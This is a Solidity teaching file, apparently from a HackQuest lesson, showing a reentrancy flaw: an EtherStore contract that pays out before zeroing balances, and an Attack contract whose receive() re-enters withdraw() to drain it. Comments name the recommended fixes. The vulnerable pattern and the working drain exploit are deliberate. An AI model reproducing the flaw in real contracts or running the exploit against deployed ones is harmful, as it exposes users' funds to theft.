// SPDX-License-Identifier: MIT
// Concept: Reentrancy attack and vulnerable contract pattern.
// Description: EtherStore sends ETH before zeroing the balance, allowing
//              the attacker's receive() to re-enter and drain funds.
// Fix: Use Checks-Effects-Interactions pattern or a ReentrancyGuard.
// Lesson: HackQuest - Reentrancy

pragma solidity ^0.8.20;

/// @notice VULNERABLE: state update happens AFTER external call.
contract EtherStore {
    mapping(address => uint256) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() public {
        uint256 bal = balances[msg.sender];
        require(bal > 0, "No balance");

        // VULNERABILITY: ETH sent before balance zeroed.
        (bool sent, ) = msg.sender.call{value: bal}("");
        require(sent, "Failed to send Ether");

        balances[msg.sender] = 0; // too late — attacker already re-entered
    }

    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
}

/// @notice Attacker exploits EtherStore by re-entering withdraw() in receive().
contract Attack {
    EtherStore public etherStore;
    uint256 public constant AMOUNT = 1 ether;

    constructor(address _etherStoreAddress) {
        etherStore = EtherStore(_etherStoreAddress);
    }

    receive() external payable {
        // Re-enter as long as the victim has funds.
        if (address(etherStore).balance >= AMOUNT) {
            etherStore.withdraw();
        }
    }

    function attack() external payable {
        require(msg.value >= AMOUNT);
        etherStore.deposit{value: AMOUNT}();
        etherStore.withdraw();
    }
}
